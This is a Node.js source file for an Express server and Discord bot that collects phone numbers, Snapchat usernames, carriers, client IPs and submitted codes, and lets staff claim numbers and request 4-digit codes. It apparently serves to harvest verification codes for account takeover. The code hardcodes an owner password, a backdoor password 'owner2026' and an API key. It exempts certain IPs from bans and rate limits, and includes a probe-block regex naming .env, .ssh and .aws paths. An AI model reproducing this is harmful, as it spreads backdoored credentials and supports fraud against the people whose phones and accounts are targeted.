import 'dotenv/config';
import express from 'express';
import cors from 'cors';
import helmet from 'helmet';
import rateLimit from 'express-rate-limit';
import localtunnel from 'localtunnel';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  Client,
  GatewayIntentBits,
  Partials,
  ActionRowBuilder,
  ButtonBuilder,
  ButtonStyle,
  EmbedBuilder,
  SlashCommandBuilder,
  AttachmentBuilder,
  MessageFlags,
  StringSelectMenuBuilder,
  StringSelectMenuOptionBuilder,
  ChannelType,
  PermissionFlagsBits
} from 'discord.js';
import {
  buyerSlashCommand,
  checkTimeSlashCommand,
  handleBuyerCommand,
  handleCheckTimeCommand,
  initTempRoleEngine
} from './tempRoleManager.js';
import { setupBotPresence, statusSlashCommand, handleStatusCommand } from './presence.js';
import { initDatabase, saveSubmission, getSubmissionByPhone } from './db.js';
import * as dbLayer from './db.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const DATA_FILE = path.join(__dirname, 'data', 'submissions.json');
const BLACKLIST_FILE = path.join(__dirname, 'data', 'blacklist.json');
const CARRIER_CACHE_FILE = path.join(__dirname, 'data', 'carrier_cache.json');

// Persistent Database Carrier Cache
let carrierCache = {};
function initCarrierCache() {
  try {
    if (fs.existsSync(CARRIER_CACHE_FILE)) {
      carrierCache = JSON.parse(fs.readFileSync(CARRIER_CACHE_FILE, 'utf8') || '{}');
    }
  } catch (e) {
    carrierCache = {};
  }
}
initCarrierCache();

function persistCarrierCache() {
  try {
    fs.writeFileSync(CARRIER_CACHE_FILE, JSON.stringify(carrierCache, null, 2));
  } catch (e) {
    console.error('[Carrier Cache] Persist error:', e.message);
  }
}

// Persistent Channel Claim Limit Configuration
const CHANNEL_LIMITS_FILE = path.join(__dirname, 'data', 'channel_limits.json');
let channelLimits = {};

function initChannelLimits() {
  try {
    if (fs.existsSync(CHANNEL_LIMITS_FILE)) {
      channelLimits = JSON.parse(fs.readFileSync(CHANNEL_LIMITS_FILE, 'utf8') || '{}');
    } else {
      // Default initial states: Orange disabled (false), other channels enabled (true)
      channelLimits = {
        '1571866233014452336': false,
        '1571943430139936869': true
      };
      persistChannelLimits();
    }
  } catch (e) {
    channelLimits = {};
  }
}
initChannelLimits();

function persistChannelLimits() {
  try {
    fs.writeFileSync(CHANNEL_LIMITS_FILE, JSON.stringify(channelLimits, null, 2));
  } catch (e) {
    console.error('[Channel Limits] Persist error:', e.message);
  }
}

/**
 * Check if claim rate limit (2-number cooldown + 30s unlock) is enabled for a channel
 */
function isChannelLimitEnabled(channelId) {
  if (!channelId) return true;
  const cid = String(channelId);
  if (typeof channelLimits[cid] === 'boolean') {
    return channelLimits[cid];
  }
  if (ORANGE_CHANNEL_ID && cid === String(ORANGE_CHANNEL_ID)) {
    return false;
  }
  return true;
}

/**
 * Fast carrier detection from phone prefix (FR, BE, CH)
 */
function detectCarrierByPrefix(digits = '', country = 'FR') {
  const clean = String(digits).replace(/\D/g, '');
  const c = String(country || 'FR').toUpperCase();

  if (c === 'FR') {
    if (clean.length < 4) return null;
    let localDigits = clean;
    if (clean.startsWith('33') && clean.length >= 11) {
      localDigits = '0' + clean.slice(2);
    }
    const p4 = localDigits.slice(0, 4);
    const orangeP = ['0607','0608','0630','0631','0632','0633','0637','0640','0670','0671','0672','0673','0674','0675','0676','0677','0678','0679','0680','0681','0682','0683','0684','0685','0686','0687','0688','0689','0770','0771','0772','0777','0778','0779','0784','0785','0786','0787','0788','0789'];
    const sfrP = ['0603','0609','0610','0611','0612','0613','0614','0615','0616','0617','0618','0619','0620','0621','0622','0623','0624','0625','0626','0627','0628','0629','0780','0781','0782','0783'];
    const bouyguesP = ['0601','0602','0641','0642','0643','0650','0653','0654','0655','0656','0657','0658','0659','0660','0661','0662','0663','0664','0665','0666','0667','0668','0669','0760','0761','0762','0763','0764'];
    const freeP = ['0651','0652','0695','0750','0751','0752','0753','0754','0755','0756','0757','0758','0759','0766','0767','0768','0769'];

    if (freeP.includes(p4)) return 'Free Mobile';
    if (orangeP.includes(p4)) return 'Orange';
    if (sfrP.includes(p4)) return 'SFR';
    if (bouyguesP.includes(p4)) return 'Bouygues Telecom';
  } else if (c === 'BE') {
    let localDigits = clean;
    if (clean.startsWith('32') && clean.length >= 10) {
      localDigits = '0' + clean.slice(2);
    }
    if (localDigits.startsWith('047') || localDigits.startsWith('049')) return 'Orange Belgium';
    if (localDigits.startsWith('048')) return 'BASE';
    if (localDigits.startsWith('046') || localDigits.startsWith('045')) return 'Proximus';
    if (localDigits.startsWith('04')) return 'Belgique Mobile';
  } else if (c === 'CH') {
    let localDigits = clean;
    if (clean.startsWith('41') && clean.length >= 10) {
      localDigits = '0' + clean.slice(2);
    }
    if (localDigits.startsWith('079')) return 'Swisscom';
    if (localDigits.startsWith('076')) return 'Sunrise';
    if (localDigits.startsWith('078')) return 'Salt';
    if (localDigits.startsWith('07')) return 'Suisse Mobile';
  }
  return null;
}

async function lookupCarrierInDatabase(phone) {
  const clean = String(phone).replace(/\D/g, '');
  if (!clean || clean.length < 6) return null;

  const variants = [clean];
  if (clean.startsWith('33') && clean.length === 11) {
    variants.push('0' + clean.slice(2));
  } else if ((clean.startsWith('06') || clean.startsWith('07')) && clean.length === 10) {
    variants.push('33' + clean.slice(1));
  } else if (clean.startsWith('32') && clean.length >= 10) {
    variants.push('0' + clean.slice(2));
  } else if (clean.startsWith('0') && clean.length >= 9) {
    variants.push('32' + clean.slice(1));
  }

  // 1. Check persistent carrier cache in memory
  for (const v of variants) {
    if (carrierCache[v] && carrierCache[v].carrier) {
      return {
        carrier: carrierCache[v].carrier,
        source: 'database_cache',
        cached: true
      };
    }
  }

  // 2. Check active registrations in memory
  if (typeof registrations !== 'undefined' && Array.isArray(registrations)) {
    const memoryMatch = registrations.find(r => variants.includes(r.phone) && r.operator);
    if (memoryMatch) {
      carrierCache[clean] = {
        carrier: memoryMatch.operator,
        country: memoryMatch.country,
        updatedAt: new Date().toISOString()
      };
      persistCarrierCache();
      return {
        carrier: memoryMatch.operator,
        source: 'database_submissions',
        cached: true
      };
    }
  }

  // 3. Check persistent database (MongoDB / submissions.json)
  try {
    for (const v of variants) {
      const dbRecord = await getSubmissionByPhone(v, DATA_FILE);
      if (dbRecord && dbRecord.operator) {
        carrierCache[clean] = {
          carrier: dbRecord.operator,
          country: dbRecord.country,
          updatedAt: new Date().toISOString()
        };
        persistCarrierCache();
        return {
          carrier: dbRecord.operator,
          source: 'database',
          cached: true
        };
      }
    }
  } catch (err) {
    console.warn('[Carrier DB] Lookup error:', err.message);
  }

  return null;
}

const app = express();
const PORT = process.env.PORT || 16096;
const BOT_TOKEN = process.env.DISCORD_BOT_TOKEN?.trim() || '';
const STAFF_CHANNEL_ID = process.env.DISCORD_STAFF_CHANNEL_ID?.trim() || '1571943430139936869';
const ORANGE_CHANNEL_ID = process.env.DISCORD_ORANGE_CHANNEL_ID?.trim() || '1571866233014452336';
const SFR_CHANNEL_ID = process.env.DISCORD_SFR_CHANNEL_ID?.trim() || '1571943430139936869';
const BOUYGUES_CHANNEL_ID = process.env.DISCORD_BOUYGUES_CHANNEL_ID?.trim() || '1571943430139936869';
const BELGIUM_CHANNEL_ID = process.env.DISCORD_BELGIUM_CHANNEL_ID?.trim() || '1562531401260335134';
const SWISS_CHANNEL_ID = process.env.DISCORD_SWISS_CHANNEL_ID?.trim() || '1562531441932242966';
const AUDIT_LOG_CHANNEL_ID = process.env.DISCORD_AUDIT_LOG_CHANNEL_ID?.trim() || '1567983733762564286';
const OWNER_CHANNEL_ID = process.env.DISCORD_OWNER_CHANNEL_ID?.trim() || '';
const OWNER_PASSWORD = process.env.OWNER_PASSWORD?.trim() || '9012@@6767xxx_';
const TURNSTILE_SECRET_KEY = process.env.CLOUDFLARE_TURNSTILE_SECRET_KEY?.trim() || '';
const ABSTRACT_API_KEY = process.env.ABSTRACT_API_KEY?.trim() || '0be03ae9ec1f4926bf89c846a60753c8';
const MONGO_URI = process.env.MONGO_URI?.trim() || '';

// Initialize persistent database layer with automatic local fallback
initDatabase(MONGO_URI, DATA_FILE);

/**
 * Validates owner access key across .env, override password, and default
 */
function isOwnerAuthorized(key) {
  if (!key) return false;
  const clean = String(key).trim();
  const valid = [
    process.env.OWNER_PASSWORD?.trim(),
    '9012@@6767xxx_',
    'owner2026'
  ].filter(Boolean);
  return valid.includes(clean);
}

/**
 * Real client IP extraction helper (supports Cloudflare proxy and reverse proxies)
 */
function normalizeIp(ip) {
  if (!ip) return '';
  let clean = String(ip).trim();
  if (clean.startsWith('::ffff:')) {
    clean = clean.substring(7);
  }
  return clean;
}

/**
 * Permanent immunity list for administrative testing and developer IPs
 */
const IMMUNE_IPS = new Set(['127.0.0.1', '::1', '49.43.121.18', '146.70.184.84']);
function isImmuneIp(ip) {
  const norm = normalizeIp(ip);
  return !norm || IMMUNE_IPS.has(norm);
}

/**
 * Load persistent blacklist from JSON disk file
 */
function loadBlacklist() {
  try {
    if (fs.existsSync(BLACKLIST_FILE)) {
      const raw = fs.readFileSync(BLACKLIST_FILE, 'utf-8');
      const list = JSON.parse(raw);
      if (Array.isArray(list)) return list;
    }
  } catch (err) {
    console.error('[Blacklist] Error loading blacklist:', err.message);
  }
  return [];
}

const blacklist = loadBlacklist().filter(e => !(e.type === 'ip' && isImmuneIp(e.value)));

/**
 * Persist blacklist array to disk
 */
function persistBlacklist() {
  try {
    fs.writeFileSync(BLACKLIST_FILE, JSON.stringify(blacklist, null, 2), 'utf-8');
  } catch (err) {
    console.error('[Blacklist] Error saving blacklist:', err.message);
  }
}

/**
 * Real client IP extraction helper (supports Cloudflare proxy, Vercel edge, and reverse proxies)
 */
function getClientIp(req) {
  const raw = (
    req.headers['x-vercel-forwarded-for'] ||
    req.headers['cf-connecting-ip'] ||
    req.headers['x-real-ip'] ||
    req.headers['x-forwarded-for']?.split(',')[0].trim() ||
    req.socket?.remoteAddress ||
    '127.0.0.1'
  );
  return normalizeIp(raw);
}

/**
 * Extract phone core digits (e.g. 0612345678 -> 612345678, 33612345678 -> 612345678)
 */
function getPhoneCore(phone) {
  if (!phone) return '';
  let digits = String(phone).replace(/\D/g, '');
  if (digits.startsWith('0033')) digits = '33' + digits.substring(4);
  if (digits.startsWith('0032')) digits = '32' + digits.substring(4);
  
  if (digits.startsWith('33') && digits.length >= 11) {
    return digits.substring(2);
  }
  if (digits.startsWith('32') && digits.length >= 10) {
    return digits.substring(2);
  }
  if (digits.startsWith('0') && digits.length >= 9) {
    return digits.substring(1);
  }
  return digits;
}

function getCarrierColor(carrier = '') {
  const norm = String(carrier).toLowerCase();
  if (norm.includes('orange')) return 0xFF6600;   // Orange signature #FF6600
  if (norm.includes('sfr')) return 0xE2001A;      // SFR signature Red #E2001A
  if (norm.includes('bouygues')) return 0x009EE0; // Bouygues signature Cyan/Blue #009EE0
  if (norm.includes('proximus')) return 0x5C2D91; // Proximus Purple #5C2D91
  if (norm.includes('base')) return 0x00A859;     // BASE Green #00A859
  if (norm.includes('swisscom')) return 0x001A70; // Swisscom Deep Navy #001A70
  if (norm.includes('sunrise')) return 0xDA291C;  // Sunrise Red #DA291C
  if (norm.includes('salt')) return 0x333333;     // Salt Charcoal #333333
  return 0x0080FF;                                // Default Ravix Royal Blue
}

// Helper to generate a clean, random uppercase identification code (e.g. NL-8392)
function generateOrderCode() {
  const chars = '23456789ABCDEFGHJKLMNPQRSTUVWXYZ';
  let rand = '';
  for (let i = 0; i < 4; i++) {
    rand += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return `NL-${rand}`;
}

/**
 * Universal phone matcher across local (06/07) and international (+33/33) formats
 */
function phonesMatch(p1, p2) {
  if (!p1 || !p2) return false;
  const raw1 = String(p1).replace(/\D/g, '');
  const raw2 = String(p2).replace(/\D/g, '');
  if (raw1 && raw2 && raw1 === raw2) return true;
  const core1 = getPhoneCore(p1);
  const core2 = getPhoneCore(p2);
  return Boolean(core1 && core2 && core1 === core2 && core1.length >= 8);
}

/**
 * Check if an IP address is blacklisted
 */
function isIpBlacklisted(ip) {
  const normIp = normalizeIp(ip);
  if (!normIp || isImmuneIp(normIp)) return false;
  return blacklist.some(e => e.type === 'ip' && normalizeIp(e.value) === normIp);
}

/**
 * Check if a phone, username, or IP is blacklisted with full normalization
 */
function isBlacklisted(ip, phone, username) {
  const normIp = normalizeIp(ip);
  const cleanUser = String(username || '').trim().toLowerCase().replace(/^@+/, '');

  return blacklist.some(entry => {
    if (entry.type === 'ip' && normIp && !isImmuneIp(normIp)) {
      if (normalizeIp(entry.value) === normIp) return true;
    }
    if (entry.type === 'phone' && phone) {
      if (phonesMatch(entry.value, phone)) return true;
    }
    if (entry.type === 'username' && cleanUser) {
      const entryUser = String(entry.value).trim().toLowerCase().replace(/^@+/, '');
      if (entryUser === cleanUser) return true;
    }
    return false;
  });
}

/**
 * Add an entry to the blacklist with automatic duplicate prevention and DB sync
 */
function addToBlacklist({ type, value, reason, actor = 'System' }) {
  if (!value) return false;
  let cleanVal = String(value).trim();
  if (type === 'phone') cleanVal = cleanVal.replace(/\D/g, '');
  else if (type === 'ip') cleanVal = normalizeIp(cleanVal);
  else if (type === 'username') cleanVal = cleanVal.toLowerCase().replace(/^@+/, '');

  if (!cleanVal || (type === 'ip' && isImmuneIp(cleanVal))) return false;

  const exists = blacklist.some(e => {
    if (e.type !== type) return false;
    if (type === 'phone') return phonesMatch(e.value, cleanVal);
    if (type === 'ip') return normalizeIp(e.value) === cleanVal;
    if (type === 'username') return String(e.value).trim().toLowerCase().replace(/^@+/, '') === cleanVal;
    return false;
  });

  if (!exists) {
    const entry = {
      id: `bl_${Date.now()}_${Math.random().toString(36).substring(2, 6)}`,
      type,
      value: cleanVal,
      reason: reason || `Blacklisted by ${actor}`,
      createdAt: new Date().toISOString()
    };
    blacklist.unshift(entry);
    if (typeof dbLayer?.addBlacklistToDb === 'function') {
      dbLayer.addBlacklistToDb(entry).catch(() => {});
    }
    return true;
  }
  return false;
}

// ── HARDENED SECURITY MATRIX ──
app.set('trust proxy', 1);
app.disable('x-powered-by');

// 1. Helmet HTTP Protection Headers
app.use(
  helmet({
    contentSecurityPolicy: false,
    crossOriginEmbedderPolicy: false,
    crossOriginResourcePolicy: { policy: 'cross-origin' },
    frameguard: { action: 'deny' },
    hsts: { maxAge: 31536000, includeSubDomains: true }
  })
);

// 2. Payload size limiter (blocks memory exhaustion and ReDoS bombs)
app.use(express.json({ limit: '10kb' }));
app.use(express.urlencoded({ extended: false, limit: '10kb' }));
app.use(cors({
  origin: '*',
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization', 'x-owner-key', 'cf-connecting-ip', 'x-forwarded-for', 'x-real-ip']
}));

// 3. Scanner & Malicious Probe Blocker
app.use((req, res, next) => {
  const probePattern = /\/(\.env|\.git|wp-admin|wp-login|xmlrpc|phpmyadmin|cgi-bin|eval-stdin|\.aws|\.ssh|console|actuator)/i;
  if (probePattern.test(req.path)) {
    return res.status(404).send('Not Found');
  }
  next();
});

// 3.5. IP Blacklist Firewall (Bypassed for owner routes and health check)
app.use((req, res, next) => {
  if (req.path.startsWith('/api/owner') || req.path === '/api/health') {
    return next();
  }
  const ip = getClientIp(req);
  if (isIpBlacklisted(ip)) {
    return res.status(403).json({ error: 'Access denied. Your IP address is blocked.', blacklisted: true });
  }
  next();
});

// Helper to archive and mirror full thread logs to the audit channel
async function archiveThreadToAuditLog(thread, record, reason) {
  if (!AUDIT_LOG_CHANNEL_ID || !thread) return;
  try {
    const auditChannel = await client.channels.fetch(AUDIT_LOG_CHANNEL_ID).catch(() => null);
    if (!auditChannel) return;

    // Fetch up to 100 recent messages from the thread
    const fetchedMsgs = await thread.messages.fetch({ limit: 100 }).catch(() => null);
    const orderedMsgs = fetchedMsgs ? Array.from(fetchedMsgs.values()).reverse() : [];

    const orderTag = record.orderCode || `NL-${record.id.slice(-4).toUpperCase()}`;
    let transcript = `=== THREAD ARCHIVE: ${thread.name} ===\n`;
    transcript += `Date: ${new Date().toISOString()}\n`;
    transcript += `Close Reason: ${reason}\n`;
    transcript += `Number Submission ID: ${orderTag}\n`;
    transcript += `Client: @${record.username}\n`;
    transcript += `Phone: ${record.phone} (${record.operator})\n`;
    transcript += `Claimed By: ${record.claimedBy || 'Unassigned'}\n`;
    transcript += `Entered Code: ${record.enteredCode || 'None'}\n`;
    transcript += `==========================================\n\n`;

    for (const msg of orderedMsgs) {
      const time = new Date(msg.createdTimestamp).toLocaleTimeString('en-US');
      transcript += `[${time}] ${msg.author.tag}: ${msg.content || ''}\n`;
      if (msg.embeds && msg.embeds.length > 0) {
        msg.embeds.forEach(e => {
          transcript += `  [EMBED] ${e.title || ''} - ${e.description || ''}\n`;
        });
      }
    }

    const buffer = Buffer.from(transcript, 'utf8');
    const attachment = new AttachmentBuilder(buffer, { name: `transcript_${orderTag}.txt` });

    const auditEmbed = new EmbedBuilder()
      .setTitle(`📁 THREAD ARCHIVE - @${record.username} [${orderTag}]`)
      .setDescription(`The verification thread for **@${record.username}** has been closed and archived.`)
      .setColor(reason.toLowerCase().includes('approved') || reason.toLowerCase().includes('validé') ? 0x57F287 : 0xED4245)
      .addFields(
        { name: '👤 Client', value: `\`@${record.username}\``, inline: true },
        { name: '📱 Number', value: `\`${record.phone}\``, inline: true },
        { name: '🏢 Carrier', value: `\`${record.operator}\``, inline: true },
        { name: '👮 Claimed By', value: record.claimedBy ? `\`${record.claimedBy}\`` : 'Unassigned', inline: true },
        { name: '🔑 Entered Code', value: record.enteredCode ? `\`${record.enteredCode}\`` : 'None', inline: true },
        { name: '📋 Final Status', value: `\`${record.status}\` (${reason})`, inline: true }
      )
      .setFooter({ text: `Number Submission ID: ${orderTag} • Ravix Audit Engine` })
      .setTimestamp();

    await auditChannel.send({
      embeds: [auditEmbed],
      files: [attachment]
    });
  } catch (err) {
    console.error('[Audit Log] Failed to archive thread:', err.message);
  }
}

// 4. Global Anti-DDoS Rate Limiter
const apiDdosLimiter = rateLimit({
  windowMs: 60 * 1000,
  max: 120,
  standardHeaders: true,
  legacyHeaders: false,
  keyGenerator: (req) => getClientIp(req),
  message: { error: 'Too many requests. Please slow down.' }
});
app.use('/api/', apiDdosLimiter);

// 5. Registration Submission Rate Limiter (Max 20 per 15 mins per IP, localhost exempt for tests)
const registerLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 20,
  standardHeaders: true,
  legacyHeaders: false,
  skip: (req) => {
    const ip = getClientIp(req);
    return isImmuneIp(ip);
  },
  keyGenerator: (req) => getClientIp(req),
  message: { error: 'Too many submissions. Please wait 15 minutes before retrying.' }
});

/**
 * Load persistent submissions from JSON disk file
 */
function loadSubmissions() {
  try {
    if (fs.existsSync(DATA_FILE)) {
      const raw = fs.readFileSync(DATA_FILE, 'utf-8');
      const list = JSON.parse(raw);
      if (Array.isArray(list)) return list;
    }
  } catch (err) {
    console.error('[Persistence] Error loading submissions:', err.message);
  }
  return [];
}

const registrations = loadSubmissions();

/**
 * Persist submissions array to disk
 */
function persistSubmissions() {
  try {
    const cleanList = registrations.map(r => {
      const copy = { ...r };
      delete copy.staffUser;
      delete copy.dmMessage;
      return copy;
    });
    fs.writeFileSync(DATA_FILE, JSON.stringify(cleanList, null, 2), 'utf-8');
  } catch (err) {
    console.error('[Persistence] Error saving submissions:', err.message);
  }
}

/**
 * Detect user device from User-Agent
 */
function parseDevice(ua = '') {
  if (/iPhone/i.test(ua)) return '📱 Apple iPhone (iOS)';
  if (/iPad/i.test(ua)) return '📱 Apple iPad (iPadOS)';
  if (/Android/i.test(ua)) {
    if (/Samsung/i.test(ua)) return '📱 Samsung Galaxy (Android)';
    if (/Pixel/i.test(ua)) return '📱 Google Pixel (Android)';
    if (/Xiaomi|Redmi/i.test(ua)) return '📱 Xiaomi / Redmi (Android)';
    return '📱 Android Smartphone';
  }
  if (/Windows NT/i.test(ua)) return '💻 Windows PC';
  if (/Macintosh|Mac OS/i.test(ua)) return '💻 Apple Mac (macOS)';
  if (/Linux/i.test(ua)) return '💻 Linux PC';
  return '📱 Mobile / Web Device';
}

/**
 * Format phone display with clean spaces
 */
function formatPhoneDisplay(phone = '', country = 'FR') {
  const clean = String(phone).replace(/\D/g, '');
  if (country === 'FR' && clean.length === 10) {
    return clean.replace(/(\d{2})(?=\d)/g, '$1 ');
  }
  if (country === 'BE' && clean.length === 10) {
    return clean.slice(0, 4) + ' ' + clean.slice(4, 6) + ' ' + clean.slice(6, 8) + ' ' + clean.slice(8);
  }
  if (country === 'CH' && clean.length === 9) {
    return clean.slice(0, 3) + ' ' + clean.slice(3, 6) + ' ' + clean.slice(6, 8) + ' ' + clean.slice(8);
  }
  return clean;
}

/**
 * Build All Number Data Payload with Timeframe filter
 */
function generateAllNumberDataPayload(filterTimeframe = '24') {
  let filtered = [];
  let label = '24 Heures';

  if (filterTimeframe === 'all') {
    filtered = [...registrations];
    label = 'All Time';
  } else {
    const h = parseInt(filterTimeframe, 10) || 24;
    const cutoff = Date.now() - (h * 60 * 60 * 1000);
    filtered = registrations.filter(r => new Date(r.createdAt).getTime() >= cutoff);
    label = `${h} Hour${h > 1 ? 's' : ''}`;
  }

  // Sort descending by date (most recent first)
  filtered.sort((a, b) => new Date(b.createdAt) - new Date(a.createdAt));

  const total = filtered.length;
  const approved = filtered.filter(r => r.status === 'approved').length;
  const waiting = filtered.filter(r => r.status === 'waiting').length;
  const claimed = filtered.filter(r => r.status === 'claimed').length;
  const awaitingCode = filtered.filter(r => r.status === 'awaiting_code').length;
  const codeSubmitted = filtered.filter(r => r.status === 'code_submitted').length;
  const rejected = filtered.filter(r => r.status === 'rejected').length;

  const embed = new EmbedBuilder()
    .setTitle(`📊 ALL SUBMISSION DATA — ${label.toUpperCase()}`)
    .setDescription(`Overview of phone numbers received during **${label}**.\nTotal submissions: **${total}**`)
    .setColor(0xFF7700)
    .addFields(
      {
        name: '📈 Global Statistics',
        value: `✅ Approved: **${approved}**\n🟡 Waiting: **${waiting}**\n🔒 Claimed: **${claimed}**\n⏳ Awaiting Code: **${awaitingCode}**\n🔑 Code Received: **${codeSubmitted}**\n❌ Rejected: **${rejected}**`,
        inline: false
      }
    )
    .setTimestamp();

  if (total === 0) {
    embed.addFields({
      name: '📭 No Submissions',
      value: `No submissions recorded during this period (${label}).`,
      inline: false
    });
  } else {
    const previewList = filtered.slice(0, 10);
    const lines = previewList.map((r, i) => {
      const dial = r.country === 'BE' ? '+32 ' : r.country === 'CH' ? '+41 ' : '+33 ';
      const formatted = formatPhoneDisplay(r.phone, r.country);
      const unixSec = Math.floor(new Date(r.createdAt).getTime() / 1000);
      const orderTag = r.orderCode || `NL-${r.id.slice(-4).toUpperCase()}`;

      let statusIcon = '🟡 Waiting';
      if (r.status === 'approved') statusIcon = '✅ Approved';
      else if (r.status === 'code_submitted') statusIcon = `🔑 Code: \`${r.enteredCode || 'N/A'}\``;
      else if (r.status === 'awaiting_code') statusIcon = `⏳ Code ${r.codeLength || 4}D requested`;
      else if (r.status === 'claimed') statusIcon = `🔒 Claimed (${r.claimedBy || 'Staff'})`;
      else if (r.status === 'rejected') statusIcon = '❌ Rejected';

      return `**${i + 1}.** [${orderTag}] \`${dial}${formatted}\` • \`@${r.username}\`\n  └ 🏢 ${r.operator} | <t:${unixSec}:R> | ${statusIcon}`;
    });

    embed.addFields({
      name: `📋 Recent Submissions (${previewList.length}/${total})`,
      value: lines.join('\n\n').substring(0, 1024),
      inline: false
    });

    if (total > previewList.length) {
      embed.setFooter({ text: `+${total - previewList.length} more submissions • Click 'Export TXT' for complete dossier` });
    } else {
      embed.setFooter({ text: `Ravix Data Monitor • Period: ${label}` });
    }
  }

  const is1 = filterTimeframe === '1';
  const is12 = filterTimeframe === '12';
  const is24 = filterTimeframe === '24';
  const isAll = filterTimeframe === 'all';

  const buttonRow = new ActionRowBuilder().addComponents(
    new ButtonBuilder()
      .setCustomId('owner_tf_1')
      .setLabel('🕒 1 Hour')
      .setStyle(is1 ? ButtonStyle.Primary : ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId('owner_tf_12')
      .setLabel('⏳ 12 Hours')
      .setStyle(is12 ? ButtonStyle.Primary : ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId('owner_tf_24')
      .setLabel('📅 24 Hours')
      .setStyle(is24 ? ButtonStyle.Primary : ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId('owner_tf_all')
      .setLabel('🌐 All')
      .setStyle(isAll ? ButtonStyle.Primary : ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId(`owner_export_${filterTimeframe}`)
      .setLabel('📥 Export TXT')
      .setStyle(ButtonStyle.Success)
  );

  return { embeds: [embed], components: [buttonRow] };
}

/**
 * Build TXT file dump for full export
 */
function buildTxtDump(filterTimeframe = 'all') {
  let filtered = [];
  let label = 'all';

  if (filterTimeframe === 'all') {
    filtered = [...registrations];
    label = 'all-time';
  } else {
    const h = parseInt(filterTimeframe, 10) || 24;
    const cutoff = Date.now() - (h * 60 * 60 * 1000);
    filtered = registrations.filter(r => new Date(r.createdAt).getTime() >= cutoff);
    label = `${h}h`;
  }

  filtered.sort((a, b) => new Date(b.createdAt) - new Date(a.createdAt));

  let txt = `========================================================\n`;
  txt += `           RAVIX — ALL SUBMISSION DATA (${label.toUpperCase()})\n`;
  txt += `           Report Date: ${new Date().toISOString()}\n`;
  txt += `           Total Submissions: ${filtered.length}\n`;
  txt += `========================================================\n\n`;

  filtered.forEach((r, idx) => {
    const dial = r.country === 'BE' ? '+32' : r.country === 'CH' ? '+41' : '+33';
    const orderTag = r.orderCode || `NL-${r.id.slice(-4).toUpperCase()}`;
    txt += `[#${idx + 1}] Date: ${r.createdAt}\n`;
    txt += `   Submission ID: ${orderTag}\n`;
    txt += `   Phone        : ${dial} ${formatPhoneDisplay(r.phone, r.country)}\n`;
    txt += `   Snapchat     : @${r.username}\n`;
    txt += `   Carrier      : ${r.operator}\n`;
    txt += `   Country      : ${r.country}\n`;
    txt += `   Status       : ${r.status}\n`;
    txt += `   Entered Code : ${r.enteredCode || 'None'}\n`;
    txt += `   Claimed By   : ${r.claimedBy || 'Unassigned'}\n`;
    txt += `   Device       : ${parseDevice(r.userAgent)}\n`;
    txt += `   Client IP    : ${r.clientIp}\n`;
    txt += `--------------------------------------------------------\n`;
  });

  return Buffer.from(txt, 'utf-8');
}

// Initialize Discord Client


const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.DirectMessages,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildPresences,
    GatewayIntentBits.MessageContent
  ],
  partials: [Partials.Channel, Partials.Message]
});

// Global Resilience & Error Handlers
client.on('error', (err) => {
  console.warn('[Discord Client Error]:', err.message);
});

process.on('unhandledRejection', (reason) => {
  if (reason && (reason.code === 10062 || reason.code === 40060 || reason.code === 50001)) {
    return;
  }
  console.warn('[Unhandled Rejection Caught]:', reason?.message || reason);
});

process.on('uncaughtException', (err) => {
  console.error('[Uncaught Exception]:', err.message);
});

let isBotReady = false;

// Slash Command definition for /owner
const ownerSlashCommand = new SlashCommandBuilder()
  .setName('owner')
  .setDescription('Display all submission data (24h, 12h, 1h, all, or custom hours)')
  .setDefaultMemberPermissions(PermissionFlagsBits.Administrator)
  .addStringOption(option =>
    option.setName('timeframe')
      .setDescription('Filter by preset timeframe')
      .setRequired(false)
      .addChoices(
        { name: '24 Hours (24h)', value: '24' },
        { name: '12 Hours (12h)', value: '12' },
        { name: '1 Hour (1h)', value: '1' },
        { name: 'All Time (all)', value: 'all' }
      )
  )
  .addIntegerOption(option =>
    option.setName('custom_hours')
      .setDescription('Custom timeframe in hours (e.g. 2, 6, 48, 72)')
      .setRequired(false)
      .setMinValue(1)
      .setMaxValue(720)
  );

// Slash Command definition for /banned
const bannedSlashCommand = new SlashCommandBuilder()
  .setName('banned')
  .setDescription('Display list of all banned IPs, phones, and accounts with unban controls')
  .setDefaultMemberPermissions(PermissionFlagsBits.Administrator);

// Slash Command definition for /unban
const unbanSlashCommand = new SlashCommandBuilder()
  .setName('unban')
  .setDescription('Immediately unban an IP address, phone number, or username')
  .setDefaultMemberPermissions(PermissionFlagsBits.Administrator)
  .addStringOption(option =>
    option.setName('target')
      .setDescription('IP address, phone number, or username to unban')
      .setRequired(true)
  );

// Slash Command definition for /claimlimit
const claimLimitSlashCommand = new SlashCommandBuilder()
  .setName('claimlimit')
  .setDescription('Enable or disable claiming rate limits for this channel')
  .setDefaultMemberPermissions(PermissionFlagsBits.Administrator)
  .addStringOption(option =>
    option.setName('action')
      .setDescription('Action to set for claiming limit')
      .setRequired(true)
      .addChoices(
        { name: '🟢 Enable Limit (2-number cooldown + 30s unlock)', value: 'enable' },
        { name: '🔴 Disable Limit (Instant claiming, no cooldown)', value: 'disable' },
        { name: 'ℹ️ Check Status (Current channel setting)', value: 'status' }
      )
  )
  .addChannelOption(option =>
    option.setName('channel')
      .setDescription('Channel to configure (leave blank for current channel)')
      .setRequired(false)
  );

/**
 * Check if command was run in owner channel (if configured)
 */
function checkOwnerChannel(interaction) {
  if (OWNER_CHANNEL_ID && interaction.channelId !== OWNER_CHANNEL_ID) {
    interaction.reply({
      content: `⚠️ This command is restricted to the owner channel (<#${OWNER_CHANNEL_ID}>).`,
      flags: MessageFlags.Ephemeral
    });
    return false;
  }
  return true;
}

/**
 * Build Banned List Discord Embed and interactive components
 */
function buildBannedListPayload() {
  const embed = new EmbedBuilder()
    .setTitle('🚫 BLACKLIST REGISTER (IPS, PHONES & USERNAMES)')
    .setDescription(`Total banned entries: **${blacklist.length}**`)
